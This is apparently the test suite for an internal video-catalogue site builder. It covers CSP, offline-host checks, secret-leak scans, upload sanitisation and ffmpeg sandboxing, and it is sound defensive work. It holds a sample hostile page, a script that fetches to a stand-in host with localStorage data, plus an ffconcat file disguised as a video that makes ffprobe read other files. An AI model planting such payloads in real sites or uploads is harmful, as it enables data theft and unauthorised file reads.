"""The whole build: catalogue, stamped pages, and the offline and secret checks."""

import contextlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "builder"))
sys.path.insert(0, str(ROOT / "tools"))

import build_catalog  # noqa: E402
import mock_gitlab  # noqa: E402
from oetube import site, thumbs  # noqa: E402

JPEG = (ROOT / "mock" / "videos" / "rag" / "rag-over-a-messy-wiki.jpg").read_bytes()
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 32  # the signature is all the check reads
# What an uploader might try to publish as a web page on the site's own address.
PAGE = "<!doctype html><script>/* oetube-uploaded-page */ fetch('//x.invalid/' + localStorage.length)</script>"


def run_build(argv, env=None):
    """Run the builder in-process. Returns (exit code, stdout, stderr)."""
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = build_catalog.main(argv, dict(env or {}))
    return code, out.getvalue(), err.getvalue()


def csp_of(page: Path) -> str:
    match = re.search(r'http-equiv="Content-Security-Policy" content="([^"]*)"', page.read_text("utf-8"))
    return match.group(1) if match else ""


class BuildCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(prefix="oetube-test-")
        self.tmp = Path(self._tmp.name)
        self.out = self.tmp / "public"

    def tearDown(self):
        self._tmp.cleanup()

    def args(self, *extra):
        return ["--out", str(self.out), "--cache-dir", str(self.tmp / "cache")] + list(extra)


class DemoBuild(BuildCase):
    def test_demo_site_is_complete_and_self_contained(self):
        code, out, err = run_build(self.args("--demo"))
        self.assertEqual(code, 0, err)
        self.assertIn("15 videos (12 GitLab, 3 Confluence)", out)

        catalogue = json.loads((self.out / "catalog.json").read_text("utf-8"))
        self.assertEqual(catalogue["version"], 1)
        self.assertEqual(len(catalogue["videos"]), 15)
        ids = [video["id"] for video in catalogue["videos"]]
        self.assertEqual(len(ids), len(set(ids)))
        known = {cat["id"] for cat in catalogue["categories"]}
        dates = [video["date"] or "" for video in catalogue["videos"]]
        self.assertEqual(dates, sorted(dates, reverse=True), "newest first")
        for video in catalogue["videos"]:
            self.assertTrue(video["title"])
            self.assertTrue(set(video["categories"]) <= known, video["id"])
            self.assertEqual(video["media"]["type"], "file")
            self.assertTrue((self.out / video["media"]["url"]).is_file())
            if video["thumb"]:
                self.assertTrue((self.out / video["thumb"]).is_file())

        # Transcripts sit next to three of the sample videos; the demo copies
        # them into the site, and every other video has none.
        with_transcript = {video["id"]: video["transcript"] for video in catalogue["videos"] if video["transcript"]}
        self.assertEqual(sorted(with_transcript), [
            "gl:agents/2026-11-24_triage-agent-tool-use.webm",
            "gl:rag/rag-over-a-messy-wiki.webm",
            "gl:security/red-teaming-internal-chatbot.webm",
        ])
        for transcript in with_transcript.values():
            self.assertEqual(transcript["type"], "file")
            self.assertTrue((self.out / transcript["url"]).is_file())
        copied = (self.out / with_transcript["gl:agents/2026-11-24_triage-agent-tool-use.webm"]["url"]).read_text("utf-8")
        self.assertIn("00:06 **Mira:**", copied)

        for page in ("index.html", "probe.html"):
            text = (self.out / page).read_text("utf-8")
            self.assertEqual(text.count("DEMO — SAMPLE DATA ONLY"), 2, page)
            policy = csp_of(self.out / page)
            self.assertIn("default-src 'none'", policy)
            self.assertIn("script-src 'self'", policy)
            self.assertNotIn("unsafe", policy)
            self.assertNotIn("http", policy, "a demo build may load from nowhere but itself")

    def test_layers_apply_in_order(self):
        code, _, err = run_build(self.args("--demo"))
        self.assertEqual(code, 0, err)
        videos = {v["id"]: v for v in json.loads((self.out / "catalog.json").read_text("utf-8"))["videos"]}
        # File name only: title and date come from the name.
        bare = videos["gl:2026-11-14_lightning-demos-november.webm"]
        self.assertEqual(bare["date"], "2026-11-14")
        self.assertEqual(bare["categories"], ["uncategorised"])
        # Sidecar next to the video.
        sidecar = videos["gl:agents/2026-11-24_triage-agent-tool-use.webm"]
        self.assertEqual(sidecar["title"], "Building a triage agent with tool use")
        self.assertEqual(sidecar["models"], ["Atlas-7"])
        # A central override in the OETube project wins over the sidecar for
        # the fields it sets, and leaves the rest alone.
        overridden = videos["gl:multimodal/reading-architecture-diagrams.webm"]
        self.assertEqual(overridden["categories"], ["multimodal", "demos-and-showcases"])
        self.assertEqual(overridden["tags"], ["vision", "diagrams", "documents", "architecture"])
        self.assertEqual(overridden["title"], "Reading diagrams: multimodal models on architecture docs")
        self.assertEqual(overridden["models"], ["Vega Vision"])

    def test_output_directory_is_checked(self):
        code, _, err = run_build(["--demo", "--out", str(ROOT / "site")])
        self.assertEqual(code, 1)
        self.assertIn("--out must not be", err)


class Settings(BuildCase):
    ENV = {
        "OETUBE_GITLAB_URL": "https://gitlab.corp.example/",
        "OETUBE_VIDEOS_PROJECT": "/ai/videos/",
        "OETUBE_OAUTH_APP_ID": "0123456789abcdef",
        "OETUBE_CONFLUENCE_URL": "https://wiki.corp.example/confluence",
        "OETUBE_EXTRA_MEDIA_HOSTS": "https://objects.corp.example",
        "OETUBE_BANNER_TEXT_TOP": "TOP <b>&</b> \"quoted\"",
        "OETUBE_BANNER_TEXT_BOTTOM": "BOTTOM",
        "OETUBE_DEFAULT_THEME": "geocities",
        "OETUBE_MEDIA_DELIVERY": "header-proxy",
        "CI_JOB_TOKEN": "job-token-0123456789",
        "OETUBE_CONFLUENCE_TOKEN": "confluence-token-0123456789",
    }

    def build(self, **changes):
        env = dict(self.ENV)
        env.update(changes)
        argv = self.args("--videos-dir", str(ROOT / "mock" / "videos"), "--confluence-fixture", str(ROOT / "mock" / "confluence"),
                         "--content", str(ROOT / "mock" / "content"))
        return run_build(argv, env)

    def test_settings_reach_the_site_and_secrets_do_not(self):
        code, _, err = self.build()
        self.assertEqual(code, 0, err)
        config = json.loads((self.out / "config.json").read_text("utf-8"))
        self.assertEqual(config["gitlab"]["url"], "https://gitlab.corp.example")
        self.assertEqual(config["gitlab"]["project"], "ai/videos")
        self.assertEqual(config["gitlab"]["delivery"], "header-proxy")
        self.assertEqual(config["confluence"]["url"], "https://wiki.corp.example/confluence")

        page = (self.out / "index.html").read_text("utf-8")
        self.assertIn('data-default-theme="geocities"', page)
        self.assertIn("TOP &lt;b&gt;&amp;&lt;/b&gt;", page)
        self.assertNotIn("<b>&</b>", page)
        self.assertIn("BOTTOM", page)

        policy = csp_of(self.out / "index.html")
        self.assertIn("media-src 'self' blob: https://gitlab.corp.example https://wiki.corp.example https://objects.corp.example", policy)
        self.assertIn("connect-src 'self' https://gitlab.corp.example;", policy)

        everything = b"".join(path.read_bytes() for path in self.out.rglob("*") if path.is_file())
        self.assertNotIn(b"job-token-0123456789", everything)
        self.assertNotIn(b"confluence-token-0123456789", everything)

        catalogue = json.loads((self.out / "catalog.json").read_text("utf-8"))
        kinds = {video["media"]["type"] for video in catalogue["videos"]}
        self.assertEqual(kinds, {"gitlab", "confluence"})
        self.assertFalse((self.out / "media").exists(), "videos are not copied into a real site")

        # Transcripts stay in the videos project too: the catalogue only says
        # where each one is, and the viewer's own GitLab access reads it.
        self.assertEqual(config["transcripts"], "gitlab")
        videos = {video["id"]: video for video in catalogue["videos"]}
        self.assertEqual(videos["gl:agents/2026-11-24_triage-agent-tool-use.webm"]["transcript"],
                         {"type": "gitlab", "path": "agents/2026-11-24_triage-agent-tool-use.transcript.md", "ref": "HEAD"})
        self.assertIsNone(videos["gl:evals/evals-before-prompts.webm"]["transcript"])
        self.assertIsNone(videos["cf:98765:ai-guild-quarterly-update.webm"]["transcript"])
        self.assertFalse((self.out / "transcripts").exists())
        self.assertNotIn(b"So here is the tool loop", everything)

    def test_transcripts_can_be_copied_into_the_site(self):
        code, _, err = self.build(OETUBE_TRANSCRIPTS="site")
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads((self.out / "config.json").read_text("utf-8"))["transcripts"], "site")
        videos = {video["id"]: video for video in json.loads((self.out / "catalog.json").read_text("utf-8"))["videos"]}
        transcript = videos["gl:agents/2026-11-24_triage-agent-tool-use.webm"]["transcript"]
        self.assertEqual(transcript["type"], "file")
        self.assertTrue(transcript["url"].endswith(".json"))
        self.assertIn("So here is the tool loop", json.loads((self.out / transcript["url"]).read_text("utf-8"))["text"])
        self.assertEqual(videos["gl:agents/2026-11-24_triage-agent-tool-use.webm"]["media"]["type"], "gitlab")
        self.assertEqual(len(list((self.out / "transcripts").iterdir())), 3)

    def test_empty_and_oversized_transcripts_are_left_out(self):
        videos_dir = self.tmp / "videos"
        videos_dir.mkdir()
        for name in ("empty", "huge", "fine"):
            (videos_dir / (name + ".mp4")).write_bytes(b"video")
        (videos_dir / "empty.transcript.md").write_text("", "utf-8")
        (videos_dir / "huge.transcript.md").write_text("word " * 500000, "utf-8")
        (videos_dir / "fine.transcript.md").write_text("00:00 Hello\n", "utf-8")
        for mode in ("gitlab", "site"):
            env = dict(self.ENV, OETUBE_TRANSCRIPTS=mode, OETUBE_CONFLUENCE_URL="")
            code, out, err = run_build(self.args("--videos-dir", str(videos_dir)), env)
            self.assertEqual(code, 0, err)
            self.assertIn("empty.transcript.md: the transcript is empty", out)
            self.assertIn("huge.transcript.md: the transcript is over 2 MB", out)
            videos = {video["id"]: video for video in json.loads((self.out / "catalog.json").read_text("utf-8"))["videos"]}
            self.assertIsNone(videos["gl:empty.mp4"]["transcript"], mode)
            self.assertIsNone(videos["gl:huge.mp4"]["transcript"], mode)
            self.assertEqual(videos["gl:fine.mp4"]["transcript"]["type"], "gitlab" if mode == "gitlab" else "file")

    def test_every_theme_is_known_to_the_builder_and_the_pages(self):
        self.assertEqual(site.THEMES, ("system", "light", "dark", "geocities", "crayon", "sketch"))
        scripts = {name: (ROOT / "site" / "js" / name).read_text("utf-8")
                   for name in ("theme-init.js", "profile.js", "ui/shell.js", "ui/settings.js")}
        pages = [(ROOT / "site" / name).read_text("utf-8") for name in ("index.html", "probe.html")]
        for theme in site.THEMES:
            code, _, err = self.build(OETUBE_DEFAULT_THEME=theme)
            self.assertEqual(code, 0, err)
            self.assertIn('data-default-theme="%s"' % theme, (self.out / "probe.html").read_text("utf-8"))
            if theme == "system":
                continue
            for name, text in scripts.items():
                self.assertIn("'%s'" % theme, text, "%s does not know the %s theme" % (name, theme))
            self.assertIn(".theme-card-%s " % theme, (ROOT / "site" / "css" / "base.css").read_text("utf-8"))
            if theme not in ("light", "dark"):
                sheet = ROOT / "site" / "css" / (theme + ".css")
                self.assertIn('html[data-theme="%s"]' % theme, sheet.read_text("utf-8"))
                for page in pages:
                    self.assertIn('href="css/%s.css"' % theme, page)

    def test_bad_values_fail_the_build(self):
        code, _, err = self.build(OETUBE_MEDIA_DELIVERY="carrier-pigeon")
        self.assertEqual(code, 1)
        self.assertIn("OETUBE_MEDIA_DELIVERY must be one of", err)
        code, _, err = self.build(OETUBE_EXTRA_MEDIA_HOSTS="objects.corp.example/path")
        self.assertEqual(code, 1)
        self.assertIn("OETUBE_EXTRA_MEDIA_HOSTS", err)
        code, _, err = self.build(OETUBE_TRANSCRIPTS="everywhere")
        self.assertEqual(code, 1)
        self.assertIn("OETUBE_TRANSCRIPTS must be one of gitlab, site", err)
        code, _, err = self.build(OETUBE_DEFAULT_THEME="watercolour")
        self.assertEqual(code, 1)
        self.assertIn("OETUBE_DEFAULT_THEME must be one of", err)

    def test_missing_sign_in_settings_warn_and_strict_mode_fails(self):
        code, out, _ = self.build(OETUBE_OAUTH_APP_ID="")
        self.assertEqual(code, 0)
        self.assertIn("OETUBE_OAUTH_APP_ID is not set", out)
        code, _, err = self.build(OETUBE_OAUTH_APP_ID="", OETUBE_STRICT="1")
        self.assertEqual(code, 2)
        self.assertIn("strict", err)


class Checks(BuildCase):
    def site_copy(self):
        copy = self.tmp / "site"
        shutil.copytree(str(ROOT / "site"), str(copy))
        return copy

    def test_reference_to_an_outside_host_fails_the_build(self):
        copy = self.site_copy()
        with (copy / "js" / "app.js").open("a", encoding="utf-8") as handle:
            handle.write("\nimport 'https://cdn.jsdelivr.net/npm/left-pad/index.js';\n")
        (copy / "css" / "extra.css").write_text("@import url(//fonts.googleapis.com/css?family=Inter);\n", "utf-8")
        code, _, err = run_build(self.args("--demo", "--site", str(copy)))
        self.assertEqual(code, 1)
        self.assertIn("offline check: js/app.js", err)
        self.assertIn("cdn.jsdelivr.net", err)
        self.assertIn("fonts.googleapis.com", err)

    def test_shipped_site_has_no_outside_references(self):
        self.assertEqual(site.offline_violations(ROOT / "site", []), [])

    def test_configured_hosts_are_allowed(self):
        folder = self.tmp / "s"
        folder.mkdir()
        (folder / "a.js").write_text("fetch('https://git.intranet.lan:8443/api/v4');\n// see http://www.w3.org/2000/svg\n", "utf-8")
        self.assertEqual(site.offline_violations(folder, ["https://git.intranet.lan:8443"]), [])
        self.assertEqual(site.offline_violations(folder, []), ["a.js:1 refers to git.intranet.lan:8443"])
        (folder / "b.css").write_text("@import 'https://example.com/x.css';\n", "utf-8")
        self.assertEqual(len(site.offline_violations(folder, ["https://git.intranet.lan:8443"])), 1)

    def test_secret_in_output_is_reported(self):
        folder = self.tmp / "s"
        folder.mkdir()
        (folder / "config.json").write_text('{"oops": "confluence-token-0123456789"}', "utf-8")
        leaks = site.secret_leaks(folder, {"OETUBE_CONFLUENCE_TOKEN": "confluence-token-0123456789", "CI_JOB_TOKEN": ""})
        self.assertEqual(leaks, ["config.json contains the value of OETUBE_CONFLUENCE_TOKEN"])

    def test_page_without_banner_fails_the_build(self):
        copy = self.site_copy()
        (copy / "extra.html").write_text("<!DOCTYPE html><html><head></head><body>no banner here</body></html>", "utf-8")
        code, _, err = run_build(self.args("--demo", "--site", str(copy)))
        self.assertEqual(code, 1)
        self.assertIn("extra.html", err)


class ConfluenceOverHttp(BuildCase):
    """The builder's real Confluence client, against the mock server."""

    TOKEN = "confluence-token-0123456789"

    def setUp(self):
        super().setUp()
        self.servers = []
        self.server, self.base = self.start_server(ROOT / "mock" / "confluence")

    def start_server(self, confluence_dir):
        options = mock_gitlab.parse_args([
            "--port", "0", "--confluence", str(confluence_dir), "--confluence-token", self.TOKEN,
        ])
        server = mock_gitlab.make_server(options)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.servers.append(server)
        return server, "http://127.0.0.1:%d/confluence" % server.server_address[1]

    def tearDown(self):
        for server in self.servers:
            server.shutdown()
            server.server_close()
        super().tearDown()

    def build(self, **changes):
        env = {"OETUBE_CONFLUENCE_URL": self.base, "OETUBE_CONFLUENCE_PAGE_IDS": "98765", "OETUBE_CONFLUENCE_TOKEN": self.TOKEN}
        env.update(changes)
        return run_build(self.args("--content", str(ROOT / "mock" / "content")), env)

    def test_page_attachments_become_videos(self):
        code, out, err = self.build()
        self.assertEqual(code, 0, err)
        self.assertIn("3 videos (0 GitLab, 3 Confluence)", out)
        videos = json.loads((self.out / "catalog.json").read_text("utf-8"))["videos"]
        for video in videos:
            self.assertEqual(video["media"]["type"], "confluence")
            self.assertTrue(video["media"]["download"].startswith("/download/attachments/98765/"))
        self.assertEqual(sum(1 for video in videos if video["thumb"]), 2)
        self.assertIn("media-src 'self' blob: http://127.0.0.1:%d" % self.server.server_address[1], csp_of(self.out / "index.html"))

    def test_refused_token_leaves_confluence_out_unless_required(self):
        code, out, _ = self.build(OETUBE_CONFLUENCE_TOKEN="wrong-token-0123456789")
        self.assertEqual(code, 0)
        self.assertIn("HTTP 401", out)
        self.assertIn("left out of this build", out)
        code, _, err = self.build(OETUBE_CONFLUENCE_TOKEN="wrong-token-0123456789", OETUBE_CONFLUENCE_REQUIRED="1")
        self.assertEqual(code, 1)
        self.assertIn("HTTP 401", err)

    def test_attachment_that_is_not_an_image_is_not_published(self):
        fixture = self.tmp / "confluence"
        shutil.copytree(str(ROOT / "mock" / "confluence"), str(fixture))
        (fixture / "files" / "ai-guild-quarterly-update.jpg").write_text(PAGE, "utf-8")
        _, base = self.start_server(fixture)
        code, out, err = self.build(OETUBE_CONFLUENCE_URL=base)
        self.assertEqual(code, 0, err)
        self.assertIn("ai-guild-quarterly-update.jpg: thumbnail is not a JPEG, PNG, WebP or GIF image; skipped", out)
        videos = json.loads((self.out / "catalog.json").read_text("utf-8"))["videos"]
        self.assertEqual(sum(1 for video in videos if video["thumb"]), 1)
        assert_site_holds_no_upload(self, self.out)


def assert_site_holds_no_upload(case, out_dir, text_in_json=False):
    """Every thumbnail is a real image named for its type, and the uploaded page is nowhere.

    With text_in_json, the page may be there as text inside a JSON file (a
    transcript), which no server takes for a web page.
    """
    folder = out_dir / "thumbs"
    for path in folder.iterdir() if folder.is_dir() else ():
        case.assertEqual(thumbs.image_type(path.read_bytes()), path.suffix, path.name)
    for path in out_dir.rglob("*"):
        if path.is_file() and b"oetube-uploaded-page" in path.read_bytes():
            case.assertTrue(text_in_json, str(path))
            case.assertEqual(path.suffix, ".json", str(path))
            case.assertIsInstance(json.loads(path.read_text("utf-8")), dict, str(path))


class UploadedFiles(BuildCase):
    """What people who can upload to the videos project can get into the site."""

    ENV = {
        "OETUBE_GITLAB_URL": "https://gitlab.corp.example",
        "OETUBE_VIDEOS_PROJECT": "ai/videos",
        "OETUBE_OAUTH_APP_ID": "0123456789abcdef",
    }

    def build_from(self, files, *extra):
        videos_dir = self.tmp / "videos"
        for name, data in files.items():
            path = videos_dir / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
        code, out, err = run_build(self.args("--videos-dir", str(videos_dir), *extra), self.ENV)
        self.assertEqual(code, 0, err)
        catalog = json.loads((self.out / "catalog.json").read_text("utf-8"))
        return {video["id"]: video for video in catalog["videos"]}, out

    def test_only_real_images_become_thumbnails(self):
        videos, out = self.build_from({
            "named-page.mp4": b"v", "named-page.md": "---\nthumbnail: page.html\n---\n", "page.html": PAGE,
            "named-svg.mp4": b"v", "named-svg.md": "---\nthumbnail: /art/cover.svg\n---\n", "art/cover.svg": PAGE,
            "disguised.mp4": b"v", "disguised.png": PAGE,
            "renamed.mp4": b"v", "renamed.md": "---\nthumbnail: covers/renamed.jpg\n---\n", "covers/renamed.jpg": PNG,
            "real.mp4": b"v", "real.jpg": JPEG,
        })
        self.assertIn("thumbnail 'page.html' is not a .jpg, .jpeg, .png, .webp or .gif file; ignored", out)
        self.assertIn("thumbnail '/art/cover.svg' is not a .jpg, .jpeg, .png, .webp or .gif file; ignored", out)
        self.assertIn("disguised.png: thumbnail is not a JPEG, PNG, WebP or GIF image; skipped", out)
        for video_id in ("gl:named-page.mp4", "gl:named-svg.mp4", "gl:disguised.mp4"):
            self.assertIsNone(videos[video_id]["thumb"], video_id)
        # Named for what the file is, not for what it was called.
        self.assertTrue(videos["gl:renamed.mp4"]["thumb"].endswith(".png"))
        self.assertTrue(videos["gl:real.mp4"]["thumb"].endswith(".jpg"))
        self.assertEqual(len(list((self.out / "thumbs").iterdir())), 2)
        assert_site_holds_no_upload(self, self.out)

    def test_oversized_details_files_and_descriptions(self):
        videos, out = self.build_from({
            "huge.mp4": b"v", "huge.md": "---\ntitle: Never read\n---\n" + "x" * (1024 * 1024),
            "long.mp4": b"v", "long.md": "---\ntitle: Long\n---\n" + "word " * 20000,
        })
        self.assertIn("huge.md: the details file is over 1 MB; ignored", out)
        self.assertEqual(videos["gl:huge.mp4"]["title"], "Huge")
        self.assertIn("long.mp4: the description is over 50000 characters; cut short", out)
        self.assertEqual(videos["gl:long.mp4"]["title"], "Long")
        self.assertLessEqual(len(videos["gl:long.mp4"]["description"]), 50001)

    def test_transcripts_and_copied_videos_are_never_served_as_pages(self):
        # A server that does not know ".md" (or ".mp4") guesses the type from
        # the first bytes, so these would have been served as pages.
        webm = (ROOT / "mock" / "videos" / "rag" / "rag-over-a-messy-wiki.webm").read_bytes()
        videos, out = self.build_from({
            "talk.webm": webm, "talk.transcript.md": PAGE,
            "page.mp4": "\n  " + PAGE,
        }, "--bake-media")
        self.assertIn("page.mp4: the video file looks like a web page, not a video; left out", out)
        self.assertNotIn("gl:page.mp4", videos)
        talk = videos["gl:talk.webm"]
        self.assertTrue(talk["media"]["url"].endswith(".webm"))
        self.assertTrue(talk["transcript"]["url"].endswith(".json"))
        published = (self.out / talk["transcript"]["url"]).read_text("utf-8")
        self.assertTrue(published.startswith("{"))
        self.assertEqual(json.loads(published), {"text": PAGE})
        assert_site_holds_no_upload(self, self.out, text_in_json=True)

    def test_hostile_details_files_neither_stall_nor_stop_the_build(self):
        pointer = b"version https://git-lfs.github.com/spec/v1\noid sha256:" + b"0" * 64 + "\nsize \u00b2\n".encode("utf-8")
        start = time.monotonic()
        videos, out = self.build_from({
            "quotes.mp4": b"v", "quotes.md": "---\ntags: a" + "'" * 200000 + "\n---\n",
            "nines.mp4": b"v", "nines.md": "---\nduration: " + "9" * 400 + "\n---\n",
            "digits.mp4": b"v", "digits.md": "---\nduration: 1:" + "9" * 5000 + "\n---\n",
            "pointer.mp4": pointer,
        })
        self.assertLess(time.monotonic() - start, 10)
        self.assertEqual(len(videos["gl:quotes.mp4"]["tags"]), 1)
        self.assertIsNone(videos["gl:nines.mp4"]["duration"])
        self.assertIsNone(videos["gl:digits.mp4"]["duration"])
        self.assertIn("gl:pointer.mp4", videos)

    def test_copied_videos_keep_a_video_extension(self):
        self.assertEqual(build_catalog._media_ext(Path("talk.WEBM"), "video/webm"), ".webm")
        self.assertEqual(build_catalog._media_ext(Path("page.html"), "video/mp4"), ".mp4")
        self.assertEqual(build_catalog._media_ext(Path("page.html"), "text/html"), ".bin")


class FfmpegIsFenced(unittest.TestCase):
    """ffmpeg reads files chosen by uploaders: only local video files, and without the build's tokens."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(prefix="oetube-test-")
        self.tmp = Path(self._tmp.name)

    def tearDown(self):
        self._tmp.cleanup()

    def test_commands_carry_the_limits_and_no_tokens(self):
        calls = []

        def fake_run(args, **kwargs):
            calls.append((args, kwargs.get("env")))
            return subprocess.CompletedProcess(args, 1, b"", b"")

        secrets = {"OETUBE_CONFLUENCE_TOKEN": "secret-value-1", "OETUBE_VIDEOS_TOKEN": "secret-value-2", "CI_JOB_TOKEN": "secret-value-3"}
        with mock.patch.object(thumbs.subprocess, "run", fake_run), mock.patch.dict(os.environ, secrets):
            thumbs.probe_duration(Path("in.mp4"))
            thumbs.grab_frame(Path("in.mp4"), self.tmp / "out.jpg", 10)
        self.assertEqual([args[0] for args, _ in calls], ["ffprobe", "ffmpeg"])
        for args, env in calls:
            self.assertIsNotNone(env)
            self.assertTrue(set(env) <= set(thumbs.FFMPEG_ENV_KEYS), sorted(env))
            self.assertNotIn("secret-value", repr(env))
            source = args.index("in.mp4")
            self.assertEqual(args[args.index("-protocol_whitelist") + 1], "file")
            self.assertIn("matroska", args[args.index("-format_whitelist") + 1])
            self.assertLess(args.index("-protocol_whitelist"), source)
            self.assertLess(args.index("-format_whitelist"), source)

    def test_odd_probe_output_is_not_a_duration(self):
        for output in (b"inf\n", b"nan\n", b"-5\n", b"N/A\n", b"", b"12.6\n"):
            def fake_run(args, output=output, **kwargs):
                return subprocess.CompletedProcess(args, 0, output, b"")

            with mock.patch.object(thumbs.subprocess, "run", fake_run):
                self.assertEqual(thumbs.probe_duration(Path("in.mp4")), 13 if output == b"12.6\n" else None, output)

    @unittest.skipUnless(thumbs.ffmpeg_available(), "ffmpeg is not installed")
    def test_videos_work_and_other_formats_are_refused(self):
        source = ROOT / "mock" / "videos" / "rag" / "rag-over-a-messy-wiki.webm"
        duration = thumbs.probe_duration(source)
        self.assertTrue(duration and duration > 0)
        frame = self.tmp / "frame.jpg"
        self.assertTrue(thumbs.grab_frame(source, frame, duration))
        self.assertEqual(thumbs.image_type(frame.read_bytes()), ".jpg")
        # A concat list dressed up as a video would make ffmpeg read other files.
        shutil.copyfile(str(source), str(self.tmp / "part.webm"))
        listing = self.tmp / "list.mp4"
        listing.write_text("ffconcat version 1.0\nfile part.webm\nduration 5\n", "utf-8")
        # Without the limits, ffprobe follows the list (and would read any file it names) ...
        command = thumbs.probe_command(listing)
        for option in ("-protocol_whitelist", "-format_whitelist"):
            at = command.index(option)
            del command[at:at + 2]
        plain = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=False, timeout=60)
        self.assertEqual(plain.stdout.decode().strip(), "5.000000")
        # ... with them, it does not.
        self.assertIsNone(thumbs.probe_duration(listing))
        self.assertFalse(thumbs.grab_frame(listing, self.tmp / "other.jpg", 2))


if __name__ == "__main__":
    unittest.main()
